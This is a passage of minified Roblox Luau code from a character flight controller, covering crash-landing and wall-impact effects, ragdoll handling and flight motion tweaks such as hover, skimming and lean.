									{ CFrame = F * CFrame.new(0, -(l + L), 0) }
									)):Play()
								task.delay(1.2, function()
									pcall(function()
										P:Destroy()
									end)
								end)
							end)
						end
					end
				end
			end
			if O then
				Z(4.2 * o, math.clamp(math.floor(9 * o + 0.5), 6, 16), 1.6 * t, 2.6 * t, 18, 38, 2 * t)
				Z(6.8 * o, math.clamp(math.floor(14 * o + 0.5), 9, 24), 0.8 * t, 1.5 * t, 30, 55, 1.5 * t)
			end
			local F = O and math.clamp(math.floor(10 * o + 0.5), 6, 20) or 0
			for U = 1, F, 1 do
				local C = (math.random() * math.pi) * 2
				local J = (1.5 + math.random() * 2.5) * o
				local A = math.cos(C) * J
				local L = math.sin(C) * J
				local H = Vector3.new(E.X + A, E.Y + 6, E.Z + L)
				local O = workspace:Raycast(H, Vector3.new(0, -12, 0), D)
				local P = O and O.Position.Y or E.Y
				local u, B = X, e
				local Z = true
				if O then
					if O.Instance == workspace.Terrain then
						u = O.Material
						local U, C = runtime.tryGetTerrainColor(O.Material)
						if U then
							B = C
						else
							Z = false
						end
					elseif O.Instance:IsA("BasePart") then
						u = O.Instance.Material
						B = O.Instance.Color
					end
				end
				if Z then
					local U = (math.random(30, 70) / 100) * t
					local C = Instance.new("Part")
					C.Name = "IFlyCraterChunk"
					C.Anchored = false
					C.CanCollide = true
					C.CanQuery = false
					C.CastShadow = true
					C.Material = u
					C.Color = B
					C.Size = Vector3.new(U, U * (0.6 + math.random() * 0.8), U)
					C.CFrame = CFrame.new(E.X + A, P + 1, E.Z + L)
						* CFrame.Angles(
							math.rad(math.random(0, 360)),
							math.rad(math.random(0, 360)),
							math.rad(math.random(0, 360))
						)
					C.Parent = workspace
					local J = (Vector3.new(A, 0, L)).Unit
					C.AssemblyLinearVelocity = (J * math.random(18, 35) + Vector3.new(0, math.random(12, 26), 0))
						* o
					C.AssemblyAngularVelocity =
						Vector3.new(math.random(-15, 15), math.random(-15, 15), math.random(-15, 15))
					task.spawn(function()
						task.wait(8 + math.random() * 6)
						if not C or not C.Parent then
							return
						end
						(
							TweenService:Create(
								C,
								TweenInfo.new(1.2, Enum.EasingStyle.Linear),
								{ Transparency = 1 }
							)
						):Play()
						task.wait(1.3)
						pcall(function()
							C:Destroy()
						end)
					end)
				end
			end
			local v = Instance.new("Part")
			v.Anchored = true
			v.CanCollide = false
			v.CanQuery = false
			v.Size = Vector3.new(1, 1, 1)
			v.Transparency = 1
			v.CFrame = CFrame.new(E + u * 0.5)
			v.Parent = workspace
			local q = Instance.new("ParticleEmitter")
			q.Texture = "rbxasset://textures/particles/smoke_main.dds"
			q.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, e),
				ColorSequenceKeypoint.new(0.5, Color3.fromRGB(180, 175, 170)),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(220, 215, 210)),
			})
			q.LightEmission = 0.1
			q.LightInfluence = 0.8
			q.Size = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 2 * t),
				NumberSequenceKeypoint.new(0.5, 6 * t),
				NumberSequenceKeypoint.new(1, 0),
			})
			q.Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 0.2),
				NumberSequenceKeypoint.new(0.6, 0.6),
				NumberSequenceKeypoint.new(1, 1),
			})
			q.Speed = NumberRange.new(4 * o, 12 * o)
			q.SpreadAngle = Vector2.new(55, 55)
			q.Lifetime = NumberRange.new(1.2, 2.8)
			q.Rate = 0
			q.Parent = v
			q:Emit(math.floor(50 * o + 0.5))
			task.delay(4, function()
				pcall(function()
					v:Destroy()
				end)
			end)
		end
		function FlyController.triggerCrashLanding(C, E, A)
			if zg.locked then
				return
			end
			if Sg.locked then
				return
			end
			if C ~= workspace.Terrain then
				if not C or not C:IsA("BasePart") then
					return
				end
				if not C.CanCollide then
					return
				end
			end
			zg.locked = true
			pcall(runtime.maybeShowCrashHint)
			FlyController.resetFOV(0.4)
			local o = rootPart and rootPart.AssemblyLinearVelocity.Magnitude or 0
			if b and b.Parent then
				o = math.max(o, b.Velocity.Magnitude)
			end
			local t = math.clamp((0.3 + flightState.boostLevel * 0.3) + o / 400, 0.65, 2.4)
			if zg.conn then
				zg.conn:Disconnect()
				zg.conn = nil
			end
			flightState.flying = false
			FlyController.stopGear5Aura()
			FlyController.stopSubaruAura()
			FlyController.clearSubaruStairs()
			flightState.transitioning = false
			FlyController.updateBoostLevel(0)
			flightState.speedScale = 1
			flightState.isCharging = false
			movementKeys.F = 0
			movementKeys.B = 0
			movementKeys.L = 0
			movementKeys.R = 0
			movementKeys.U = 0
			movementKeys.D = 0
			for U = #x, 1, -1 do
				pcall(function()
					x[U]:Disconnect()
				end)
				table.remove(x, U)
			end
			if flightState.isFirstPerson then
				FlyController.exitFirstPerson()
			end
			FlyController.destroyPhysics()
			FlyController.stopSpeedLines()
			FlyController.stopShake()
			FlyController.stopFpShakeLoop()
			FlyController.stopMotionBlur()
			FlyController.stopSounds()
			FlyController.cleanupIdlePlayback()
			rootPart.AssemblyLinearVelocity = Vector3.zero
			rootPart.AssemblyAngularVelocity = Vector3.zero
			local L = workspace.CurrentCamera.CFrame.LookVector
			local X = Vector3.new(L.X, 0, L.Z)
			if X.Magnitude < 0.01 then
				X = Vector3.new(0, 0, -1)
			end
			X = X.Unit
			local P = E.Y + 3.1
			local u = Vector3.new(E.X, P, E.Z)
			rootPart.CFrame = CFrame.new(u, u + X)
			local D = Instance.new("BodyPosition")
			D.Name = "CrashBP"
			D.Position = u
			D.MaxForce = Vector3.new(9000000000, 9000000000, 9000000000)
			D.P = 100000
			D.D = 5000
			D.Parent = rootPart
			local B = Instance.new("BodyGyro")
			B.Name = "CrashBG"
			B.CFrame = CFrame.new(u, u + X)
			B.MaxTorque = Vector3.new(9000000000, 9000000000, 9000000000)
			B.P = 100000
			B.D = 5000
			B.Parent = rootPart
			humanoid.WalkSpeed = 0
			humanoid.JumpPower = 0
			humanoid.PlatformStand = false
			humanoid.AutoRotate = false
			FlyController.blockHumanoidStates()
			cameraShakeState.trauma = math.min(0.4 + t * 0.5, 1.6)
			cameraShakeState.shakeUntil = os.clock() + 3.5
			FlyController.doFlash(0.75, 0.02, 0.9)
			FlyController.startShakeLoop()
			FlyController.startFpShakeLoop()
			FlyController.spawnCrashEffect(C, E, A, t)
			task.spawn(function()
				if not flightState.sfxEnabled then
					return
				end
				local C = FlyController.makeSoundLocal(flightConfig.CRASH_SOUND_ID, false, 0)
				C.TimePosition = 2.4
				C:Play();
				(TweenService:Create(C, TweenInfo.new(0.1), { Volume = FlyController.sfxVol(1) })):Play()
				C.Ended:Connect(function()
					pcall(function()
						C:Destroy()
					end)
				end)
			end)
			task.spawn(function()
				RunService.Heartbeat:Wait()
				RunService.Heartbeat:Wait()
				local C = FlyController.loadAnim(flightConfig.CRASH_ANIM_ID)
				C.Looped = false
				C.Priority = Enum.AnimationPriority.Action4
				C:Play(0)
				local E = 0
				while C.Length <= 0 and E < 20 do
					RunService.Heartbeat:Wait()
					E = E + 1
				end
				local N = C.Length > 0 and C.Length or 6
				pcall(function()
					C.TimePosition = 3
				end)
				local A = math.max(1, N - 3)
				task.wait(A)
				pcall(function()
					C:Stop(0.3)
				end)
				local o = RaycastParams.new()
				o.FilterDescendantsInstances = { character }
				o.FilterType = Enum.RaycastFilterType.Exclude
				o.RespectCanCollide = true
				local t = workspace:Raycast(Vector3.new(u.X, u.Y + 3, u.Z), Vector3.new(0, -8, 0), o)
				if t then
					local U = t.Position.Y + 3.1
					local C = Vector3.new(u.X, U, u.Z)
					rootPart.CFrame = CFrame.new(C, C + X)
				end
				pcall(function()
					D:Destroy()
				end)
				pcall(function()
					B:Destroy()
				end)
				RunService.Heartbeat:Wait()
				if
					runtime.killed
					or flightState.isDead
					or not humanoid
					or not humanoid.Parent
					or humanoid.Health <= 0
				then
					zg.locked = false
					flightState.transitioning = false
					return
				end
				humanoid.WalkSpeed = 16
				humanoid.JumpPower = 50
				humanoid.PlatformStand = false
				humanoid.AutoRotate = true
				FlyController.resetFOV(0.8)
				FlyController.stopShake()
				FlyController.stopFpShakeLoop()
				FlyController.restoreHumanoidStates()
				zg.locked = false
				flightState.transitioning = false
			end)
		end
		function FlyController.startCrashWatcher()
			if zg.conn then
				zg.conn:Disconnect()
				zg.conn = nil
			end
			local E = RaycastParams.new()
			local N = { character }
			for U, C in ipairs(Players:GetPlayers()) do
				if C.Character then
					table.insert(N, C.Character)
				end
			end
			E.FilterDescendantsInstances = N
			E.FilterType = Enum.RaycastFilterType.Exclude
			E.RespectCanCollide = true
			local function A()
				if not flightState.flying then
					return
				end
				if zg.locked then
					return
				end
				if Sg.locked then
					return
				end
				if not flightState.crashEnabled then
					return
				end
				if not b or not b.Parent then
					return
				end
				local C = (os.clock() - flightState.lastBoostedTime) < 0.5
				local J = flightState.boostLevel >= 1
					or C
					or b.Velocity.Magnitude >= flightConfig.CRASH_SPEED_THRESHOLD
				if not J then
					return
				end
				if not runtime.isCrashDive(b.Velocity) then
					return
				end
				local N, A = FlyController.getFootY()
				if not N then
					return
				end
				local o = Vector3.new(A and A.X or rootPart.Position.X, N + 0.5, A and A.Z or rootPart.Position.Z)
				local t = workspace:Raycast(o, Vector3.new(0, -5, 0), E)
				if not t then
					return
				end
				if t.Normal:Dot(Vector3.new(0, 1, 0)) < 0.75 then
					return
				end
				if t.Instance ~= workspace.Terrain then
					if not t.Instance:IsA("BasePart") then
						return
					end
					if not t.Instance.CanCollide then
						return
					end
					if t.Instance.Transparency >= 0.95 then
						return
					end
				end
				local L = (flightState.boostLevel >= 1 or C) and flightConfig.CRASH_CONTACT_THRESHOLD * 2.4
					or flightConfig.CRASH_CONTACT_THRESHOLD
				if N - t.Position.Y > L then
					return
				end
				if zg.conn then
					zg.conn:Disconnect()
					zg.conn = nil
				end
				FlyController.triggerCrashLanding(t.Instance, t.Position, t.Normal)
			end
			local o
			o = RunService.Heartbeat:Connect(function()
				A()
			end)
			zg.conn = o
			if rootPart then
				local C
				C = rootPart.Touched:Connect(function(J)
					if not flightState.flying or zg.locked or not flightState.crashEnabled then
						return
					end
					if not J or not J.Parent then
						return
					end
					if not J.CanCollide then
						return
					end
					local N = (os.clock() - flightState.lastBoostedTime) < 0.5
					local A = flightState.boostLevel >= 1
						or N
						or b and b.Velocity.Magnitude >= flightConfig.CRASH_SPEED_THRESHOLD
					if not A then
						return
					end
					if not b or not runtime.isCrashDive(b.Velocity) then
						return
					end
					local o, t = FlyController.getFootY()
					if not o then
						return
					end
					local L =
						Vector3.new(t and t.X or rootPart.Position.X, o + 0.5, t and t.Z or rootPart.Position.Z)
					local X = workspace:Raycast(L, Vector3.new(0, -3, 0), E)
					if not X then
						return
					end
					if X.Normal:Dot(Vector3.new(0, 1, 0)) < 0.75 then
						return
					end
					if
						X.Instance ~= workspace.Terrain
						and (X.Instance:IsA("BasePart") and X.Instance.Transparency >= 0.95)
					then
						return
					end
					if o - X.Position.Y > flightConfig.CRASH_CONTACT_THRESHOLD + 0.5 then
						return
					end
					C:Disconnect()
					if zg.conn then
						zg.conn:Disconnect()
						zg.conn = nil
					end
					FlyController.triggerCrashLanding(X.Instance, X.Position, X.Normal)
				end)
				local J = zg.conn
				zg.conn = {
					Disconnect = function()
						pcall(function()
							J:Disconnect()
						end)
						pcall(function()
							C:Disconnect()
						end)
					end,
				}
			end
		end
		function FlyController.stopCrashWatcher()
			if zg.conn then
				zg.conn:Disconnect()
				zg.conn = nil
			end
			zg.locked = false
		end
		local bg = {}
		local Ig = {}
		local xg = nil
		function FlyController.applyRagdoll(U)
			if not character or not humanoid then
				return
			end
			bg = {}
			Ig = {}
			pcall(function()
				humanoid:ChangeState(Enum.HumanoidStateType.Physics)
			end)
			if g.active then
				pcall(function()
					g.active:Stop(0)
				end)
				g.active = nil
			end
			if g.replicated then
				pcall(function()
					g.replicated:Stop(0)
				end)
				g.replicated = nil
			end
			if Jg then
				pcall(function()
					Jg:Disconnect()
				end)
				Jg = nil
			end
			xg = RunService.Heartbeat:Connect(function()
				if runtime.killed then
					if xg then
						xg:Disconnect()
						xg = nil
					end
					return
				end
				if
					not humanoid
					or not humanoid.Parent
					or humanoid.Health <= 0
					or humanoid:GetState() == Enum.HumanoidStateType.Dead
				then
					if xg then
						xg:Disconnect()
						xg = nil
					end
					return
				end
				pcall(function()
					humanoid:ChangeState(Enum.HumanoidStateType.Physics)
				end)
			end)
			humanoid.PlatformStand = true
			humanoid.AutoRotate = false
			for U, C in ipairs(character:GetDescendants()) do
				if C:IsA("BasePart") then
					table.insert(Ig, { part = C, wasCanCollide = C.CanCollide })
					if C.Name ~= "HumanoidRootPart" then
						pcall(function()
							C.CanCollide = true
						end)
					end
				end
			end
			for U, C in ipairs(character:GetDescendants()) do
				if C:IsA("Motor6D") then
					pcall(function()
						C.Enabled = false
					end)
					table.insert(bg, C)
				end
			end
			if U and U.Magnitude > 0 then
				for C, J in ipairs(character:GetDescendants()) do
					if J:IsA("BasePart") then
						local C = J.Position - rootPart.Position
						pcall(function()
							J.AssemblyLinearVelocity = U
								+ Vector3.new(
									((math.random() - 0.5) * C.Magnitude) * 0.6,
									((math.random() - 0.5) * C.Magnitude) * 0.3,
									((math.random() - 0.5) * C.Magnitude) * 0.6
								)
						end)
					end
				end
			end
		end
		function FlyController.removeRagdoll()
			if xg then
				xg:Disconnect()
				xg = nil
			end
			for U, C in ipairs(bg) do
				pcall(function()
					C.Enabled = true
				end)
			end
			bg = {}
			for U, C in ipairs(Ig) do
				pcall(function()
					C.part.CanCollide = C.wasCanCollide
				end)
			end
			Ig = {}
			if humanoid and humanoid.Parent then
				humanoid.PlatformStand = false
				humanoid.AutoRotate = true
				if humanoid.Health > 0 and humanoid:GetState() ~= Enum.HumanoidStateType.Dead then
					pcall(function()
						humanoid:ChangeState(Enum.HumanoidStateType.GettingUp)
					end)
					FlyController.restoreHumanoidStates()
				end
			end
		end
		function FlyController.spawnWallCrack(C, J, E, N)
			if not flightState.vfxEnabled then
				return
			end
			N = math.clamp(N, 0.5, 2.4)
			FlyController.spawnCrackDecal(C, J, E, N)
		end
		function FlyController.spawnWallRockRing(U, J, E, A, o, t, L, X, e, O, P, u)
			if not flightState.vfxEnabled then
				return
			end
			E = math.clamp(E, 0.5, 2.4)
			local D = J.Unit
			local B = math.abs(D:Dot(Vector3.new(1, 0, 0))) < 0.98 and Vector3.new(1, 0, 0)
				or Vector3.new(0, 0, 1)
			local Z = (D:Cross(B)).Unit
			local F = (Z:Cross(D)).Unit
			local v = RaycastParams.new()
			local q = { character }
			for U, C in ipairs(Players:GetPlayers()) do
				if C.Character then
					table.insert(q, C.Character)
				end
			end
			v.FilterDescendantsInstances = q
			v.FilterType = Enum.RaycastFilterType.Exclude
			v.RespectCanCollide = true
			local h = (math.random() * math.pi) * 2
			for C = 1, L, 1 do
				local J = (h + ((C / L) * math.pi) * 2) + ((math.random() - 0.5) * ((math.pi * 2) / L)) * 0.5
				local E = t * (0.9 + math.random() * 0.25)
				local H = math.cos(J) * E
				local B = math.sin(J) * E
				local q = Z * H + F * B
				local W = (U + q) + D * 3
				local c = workspace:Raycast(W, -D * 6, v)
				if c then
					local J = c.Position
					local E, t = A, o
					local q = true
					if c.Instance == workspace.Terrain then
						E = c.Material
						local U, C = runtime.tryGetTerrainColor(E)
						if U then
							t = C
						else
							q = false
						end
					elseif c.Instance:IsA("BasePart") then
						E = c.Instance.Material
						t = c.Instance.Color
					end
					if q then
						local A = X + math.random() * (e - X)
						local o = A * (1.1 + math.random() * 0.6)
						local l = A * (0.55 + math.random() * 0.35)
						local q = workspace:Raycast(J - D * 0.05, -D * 8, v)
						local h = q and ((J - q.Position)).Magnitude or 4
						local W = math.max(0.3, ((h - 0.1) - u) / 0.45)
						o = math.min(o, W)
						local c = ((J - U)):Dot(D)
						local f = U + D * c
						local d = (f - J)
						if d.Magnitude < 0.01 then
							d = Z * H + F * B
							if d.Magnitude < 0.01 then
								d = Z
							end
						end
						local y = d.Unit
						local w = D
						if math.abs(y:Dot(w)) > 0.95 then
							w = F
						end
						local Y = (w:Cross(y)).Unit
						w = (y:Cross(Y)).Unit
						local V = CFrame.fromMatrix(J, Y, w, -y)
						local Q = math.rad(O + math.random() * (P - O))
						local r = CFrame.Angles(0, math.rad(math.random(-12, 12)), math.rad(math.random(-8, 8)))
						local k = (V * CFrame.Angles(-Q, 0, 0)) * r
						local m = Instance.new("Part")
						m.Name = "IFlyWallRock"
						m.Anchored = true
						m.CanCollide = false
						m.CanQuery = false
						m.CanTouch = false
						m.CastShadow = true
						m.Material = E
						m.Color = t
						m.Size = Vector3.new(A, o, l)
						m.CFrame = k * CFrame.new(0, -(o + u), 0)
						m.Parent = workspace
						local M = (C / L) * 0.08 + math.random() * 0.05
						task.delay(M, function()
							if not m.Parent then
								return
							end
							(TweenService:Create(
								m,
								TweenInfo.new(0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out),
								{ CFrame = k * CFrame.new(0, -o * 0.45, 0) }
								)):Play()
						end)
						task.delay(ag + math.random() * 4, function()
							if not m.Parent then
								return
							end
							m.CanCollide = false
							(TweenService:Create(
								m,
								TweenInfo.new(1.1, Enum.EasingStyle.Back, Enum.EasingDirection.In),
								{ CFrame = k * CFrame.new(0, -(o + u), 0) }
								)):Play()
							task.delay(1.2, function()
								pcall(function()
									m:Destroy()
								end)
							end)
						end)
					end
				end
			end
		end
		function FlyController.triggerWallImpact(C, J, E, N)
			if Sg.locked then
				return
			end
			if C ~= workspace.Terrain then
				if not C or not C:IsA("BasePart") then
					return
				end
				if not C.CanCollide then
					return
				end
				if C.Transparency >= 0.95 then
					return
				end
			end
			Sg.locked = true
			zg.locked = true
			pcall(runtime.maybeShowCrashHint)
			local A = rootPart and rootPart.AssemblyLinearVelocity or Vector3.zero
			local o = math.clamp(0.4 + N / 300, 0.5, 2.4)
			local t = math.clamp(0.4 + N / 100, 0.6, 4)
			if zg.conn then
				zg.conn:Disconnect()
				zg.conn = nil
			end
			Kg()
			Sg.locked = true
			flightState.flying = false
			FlyController.stopGear5Aura()
			FlyController.stopSubaruAura()
			FlyController.clearSubaruStairs()
			flightState.transitioning = false
			FlyController.updateBoostLevel(0)
			flightState.speedScale = 1
			flightState.isCharging = false
			movementKeys.F = 0
			movementKeys.B = 0
			movementKeys.L = 0
			movementKeys.R = 0
			movementKeys.U = 0
			movementKeys.D = 0
			for U = #x, 1, -1 do
				pcall(function()
					x[U]:Disconnect()
				end)
				table.remove(x, U)
			end
			if flightState.isFirstPerson then
				FlyController.exitFirstPerson()
			end
			FlyController.stopSpeedLines()
			FlyController.stopShake()
			FlyController.stopFpShakeLoop()
			FlyController.stopMotionBlur()
			FlyController.stopSounds()
			FlyController.resetFOV(0)
			if rootPart and rootPart.Parent then
				rootPart.AssemblyLinearVelocity = Vector3.zero
				rootPart.AssemblyAngularVelocity = Vector3.zero
			end
			if b and b.Parent then
				b.Velocity = Vector3.zero
			end
			FlyController.destroyPhysics()
			FlyController.cleanupIdlePlayback()
			FlyController.blockHumanoidStates()
			humanoid.AutoRotate = false
			local L = flightConfig.BOOST_SPEEDS[#flightConfig.BOOST_SPEEDS] or 600
			local X = math.clamp(N / L, 0, 1)
			local P = flightConfig.WALL_FLASH_MIN_ALPHA
				+ (flightConfig.WALL_FLASH_MAX_ALPHA - flightConfig.WALL_FLASH_MIN_ALPHA) * X
			local u = flightConfig.WALL_FLASH_MIN_DURATION
				+ (flightConfig.WALL_FLASH_MAX_DURATION - flightConfig.WALL_FLASH_MIN_DURATION) * X
			FlyController.doFlash(P, 0.02, u)
			cameraShakeState.trauma = math.min(1 + X * 0.6, 1.6)
			flightState.fpShakeTrauma = math.min(1 + X * 0.6, 1.6)
			cameraShakeState.shakeUntil = (os.clock() + t) + 0.5
			FlyController.startShakeLoop()
			FlyController.startFpShakeLoop()
			if flightState.sfxEnabled then
				local function C(U, C, J)
					local E = Instance.new("Sound")
					E.SoundId = U
					E.PlaybackSpeed = C
					E.Volume = J
					E.Looped = false
					E.Parent = rootPart
					E:Play()
					E.Ended:Connect(function()
						pcall(function()
							E:Destroy()
						end)
					end)
					task.delay(20, function()
						pcall(function()
							E:Destroy()
						end)
					end)
				end
				C(flightConfig.WALL_SFX_FLASHBANG, 0.7, FlyController.sfxVol(1))
				C(flightConfig.WALL_SFX_IMPACT_EXTRA, 1, FlyController.sfxVol(0.6))
			end
			FlyController.spawnWallCrack(C, J, E, o)
			local D = Enum.Material.Concrete
			local B = Color3.fromRGB(140, 134, 128)
			local Z = true
			local F = RaycastParams.new()
			F.FilterDescendantsInstances = { character }
			F.FilterType = Enum.RaycastFilterType.Exclude
			local v = workspace:Raycast(J + E * 0.5, -E * 2, F)
			if v then
				if v.Instance == workspace.Terrain then
					D = v.Material
					local U, C = runtime.tryGetTerrainColor(D)
					if U then
						B = C
					else
						Z = false
					end
				elseif v.Instance:IsA("BasePart") then
					D = v.Instance.Material
					B = v.Instance.Color
				end
			end
			local q = o
			if Z then
				FlyController.spawnWallRockRing(
					J,
					E,
					o,
					D,
					B,
					4.2 * o,
					math.clamp(math.floor(9 * o + 0.5), 6, 16),
					1.6 * q,
					2.6 * q,
					18,
					38,
					1.2 * q
				)
				FlyController.spawnWallRockRing(
					J,
					E,
					o,
					D,
					B,
					6.8 * o,
					math.clamp(math.floor(14 * o + 0.5), 9, 24),
					0.8 * q,
					1.5 * q,
					30,
					55,
					0.8 * q
				)
			end
			if flightState.vfxEnabled then
				local U = Instance.new("Part")
				U.Anchored = true
				U.CanCollide = false
				U.CanQuery = false
				U.Size = Vector3.new(1, 1, 1)
				U.Transparency = 1
				U.CFrame = CFrame.new(J + E * 0.3)
				U.Parent = workspace
				local C = Instance.new("ParticleEmitter")
				C.Texture = "rbxasset://textures/particles/smoke_main.dds"
				C.Color = ColorSequence.new({
					ColorSequenceKeypoint.new(0, B),
					ColorSequenceKeypoint.new(0.5, Color3.fromRGB(180, 175, 170)),
					ColorSequenceKeypoint.new(1, Color3.fromRGB(220, 215, 210)),
				})
				C.LightEmission = 0.1
				C.LightInfluence = 0.8
				C.Size = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 2 * o),
					NumberSequenceKeypoint.new(0.5, 5 * o),
					NumberSequenceKeypoint.new(1, 0),
				})
				C.Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 0.2),
					NumberSequenceKeypoint.new(0.6, 0.6),
					NumberSequenceKeypoint.new(1, 1),
				})
				C.Speed = NumberRange.new(4 * o, 12 * o)
				C.SpreadAngle = Vector2.new(65, 65)
				C.Lifetime = NumberRange.new(0.8, 2.2)
				C.Rate = 0
				C.Parent = U
				C:Emit(math.floor(40 * o))
				task.delay(3.5, function()
					pcall(function()
						U:Destroy()
					end)
				end)
			end
			local h = math.clamp(N * 0.12, 4, 28)
			local W = E * h + Vector3.new(0, h * 0.22, 0)
			FlyController.applyRagdoll(W)
			task.delay(t, function()
				if runtime.killed or flightState.isDead then
					return
				end
				pcall(function()
					FlyController.removeRagdoll()
				end)
				if humanoid and (humanoid.Parent and humanoid.Health > 0) then
					humanoid.WalkSpeed = 16
					humanoid.JumpPower = 50
					humanoid.AutoRotate = true
					FlyController.restoreHumanoidStates()
				end
				FlyController.resetFOV(0.5)
				FlyController.stopShake()
				FlyController.stopFpShakeLoop()
				Sg.locked = false
				zg.locked = false
				flightState.transitioning = false
			end)
		end
		function FlyController.startWallImpactWatcher()
			if Sg.conn then
				Sg.conn:Disconnect()
				Sg.conn = nil
			end
			if not rootPart then
				return
			end
			local E = RaycastParams.new()
			local N = { character }
			for U, C in ipairs(Players:GetPlayers()) do
				if C.Character then
					table.insert(N, C.Character)
				end
			end
			E.FilterDescendantsInstances = N
			E.FilterType = Enum.RaycastFilterType.Exclude
			E.RespectCanCollide = true
			Sg.conn = RunService.Heartbeat:Connect(function(C)
				if not flightState.flying then
					return
				end
				if Sg.locked then
					return
				end
				if not flightState.wallImpactEnabled then
					return
				end
				if not b or not b.Parent then
					return
				end
				local J = b.Velocity.Magnitude
				if J < 30 then
					return
				end
				local N = (os.clock() - flightState.lastBoostedTime) < 0.5
				if flightState.boostLevel < 1 and not N then
					return
				end
				local A = b.Velocity.Unit
				local o = math.max(2.5, (J * C) * 1.5)
				local t = workspace:Raycast(rootPart.Position, A * o, E)
				if not t then
					return
				end
				local L = t.Normal
				if math.abs(L.Y) > 0.7 and L.Y > 0 then
					return
				end
				if t.Instance ~= workspace.Terrain then
					if not t.Instance:IsA("BasePart") then
						return
					end
					if not t.Instance.CanCollide then
						return
					end
					if t.Instance.Transparency >= 0.95 then
						return
					end
				end
				if -A:Dot(L) < 0.25 then
					return
				end
				Sg.conn:Disconnect()
				Sg.conn = nil
				FlyController.triggerWallImpact(t.Instance, t.Position, t.Normal, J)
			end)
		end
		Kg = function()
			if Sg.conn then
				Sg.conn:Disconnect()
				Sg.conn = nil
			end
			Sg.locked = false
		end
		function runtime.isCrashDive(U)
			if not U or U.Magnitude < 1 then
				return false
			end
			return -U.Unit.Y
				>= math.cos(math.rad(flightState.crashDiveAngle or flightConfig.CRASH_DIVE_ANGLE_DEFAULT))
		end
		function runtime.crashWouldTrigger(U)
			if not flightState.crashEnabled or not runtime.isCrashDive(U) then
				return false
			end
			local C = (os.clock() - flightState.lastBoostedTime) < 0.5
			return flightState.boostLevel >= 1 or C or U.Magnitude >= flightConfig.CRASH_SPEED_THRESHOLD
		end
		function runtime.resetFlightExtras()
			runtime.flyT = 0
			runtime.baseVel = (b and b.Parent) and b.Velocity or Vector3.zero
			runtime.baseCF = nil
			runtime.hoverBlend, runtime.hoverPhase = 0, 0
			runtime.lean, runtime.camTurn, runtime.lastCamYaw = 0, 0, nil
			runtime.swayT, runtime.swayBlend = 0, 0
			runtime.spiralProgress, runtime.spiralDir = -1, 1
			runtime.nextSpiralAt = (os.clock() + flightConfig.SPIRAL_MIN_GAP)
				+ math.random() * (flightConfig.SPIRAL_MAX_GAP - flightConfig.SPIRAL_MIN_GAP)
			runtime.rollCooldownUntil = 0
			local U = { character }
			for C, J in ipairs(Players:GetPlayers()) do
				if J.Character then
					U[#U + 1] = J.Character
				end
			end
			local J = RaycastParams.new()
			J.FilterDescendantsInstances = U
			J.FilterType = Enum.RaycastFilterType.Exclude
			J.RespectCanCollide = true
			runtime.skimParams = J
		end
		function runtime.speedFluct()
			if not flightState.speedFluctuation then
				return 1
			end
			local U = runtime.flyT or 0
			return 1
				+ flightConfig.FLUCT_AMOUNT
				* ((0.55 * math.sin(U * 1.1) + 0.3 * math.sin(U * 2.7 + 1.3)) + 0.15 * math.sin(U * 5.3 + 2.1))
		end
		function runtime.flightVelocityExtras(C, J)
			local E = runtime.baseVel
			if E.Y < 0 and not runtime.crashWouldTrigger(E) then
				local C, J = FlyController.getFootY()
				if C and (J and runtime.skimParams) then
					local U = workspace:Raycast(
						Vector3.new(J.X, C + 0.5, J.Z),
						Vector3.new(0, -(flightConfig.SKIM_HEIGHT + 0.5), 0),
						runtime.skimParams
					)
					if U and U.Normal.Y > 0.45 then
						local J = U.Normal
						local N = E:Dot(J)
						if N < 0 then
							local U = E.Magnitude
							local C = E - J * N
							E = C.Magnitude > 0.5 and C.Unit * U or C
						end
						local A = C - U.Position.Y
						if A < flightConfig.SKIM_MIN_GAP then
							E = E + J * ((flightConfig.SKIM_MIN_GAP - A) * 12)
						end
						runtime.baseVel = E
					end
				end
			end
			local N = (not J and (flightState.hoverEnabled and flightState.boostLevel == 0)) and 1 or 0
			runtime.hoverBlend = runtime.hoverBlend + (N - runtime.hoverBlend) * math.min(C * 3, 1)
			local A = 0
			if runtime.hoverBlend > 0.001 then
				runtime.hoverPhase = runtime.hoverPhase + C * K
				A = (math.sin(runtime.hoverPhase) * S) * runtime.hoverBlend
			else
				runtime.hoverPhase = 0
			end
			return E + Vector3.new(0, A, 0)
		end
		function runtime.boostOrientation(U, C, J, E)
			local N = flightState.boostLevel > 0 and C
			local A = E.LookVector
			local o = math.atan2(-A.X, -A.Z)
			local t = 0
			if runtime.lastCamYaw and U > 0 then
				local C = o - runtime.lastCamYaw
				if C > math.pi then
					C = C - 2 * math.pi
				elseif C < -math.pi then
					C = C + 2 * math.pi
				end
				t = math.clamp((-C / U) / flightConfig.CAM_TURN_FULL_RATE, -1, 1)
			end
			runtime.lastCamYaw = o
			runtime.camTurn = runtime.camTurn + (t - runtime.camTurn) * math.min(U * 8, 1)
			local L = math.min(flightConfig.LEAN_SMOOTHING * U, 1)
			local X = 0
			if N then
				X = J
				if flightState.camBankEnabled then
					X = X + runtime.camTurn
				end
				X = math.clamp(X, -1, 1)
			end
			runtime.lean = runtime.lean + (X - runtime.lean) * L
			runtime.swayT = runtime.swayT + U
			runtime.swayBlend = runtime.swayBlend + ((N and 1 or 0) - runtime.swayBlend) * L
			local H = (math.sin(runtime.swayT * flightConfig.BOOST_SWAY_SPEED) * flightConfig.BOOST_SWAY_ROLL)
				* runtime.swayBlend
			local e = os.clock()
			local O = N and (not flightState.isCharging and not flightState.isFirstPerson)
			if runtime.spiralProgress < 0 then
				if not O then
					runtime.nextSpiralAt = math.max(runtime.nextSpiralAt, e + 2)
				elseif e >= runtime.rollCooldownUntil then
					local C = math.abs(runtime.lean)
					local J = 0
					if flightState.leanRollsEnabled and C > flightConfig.LEAN_ROLL_START then
						J = flightConfig.LEAN_ROLL_CHANCE
							* math.min((C - flightConfig.LEAN_ROLL_START) / (1 - flightConfig.LEAN_ROLL_START), 1)
					end
					if J > 0 and math.random() < 1 - (1 - J) ^ U then
						runtime.spiralProgress = 0
						runtime.spiralDir = runtime.lean > 0 and -1 or 1
					elseif flightState.spiralsEnabled and e >= runtime.nextSpiralAt then
						runtime.spiralProgress = 0
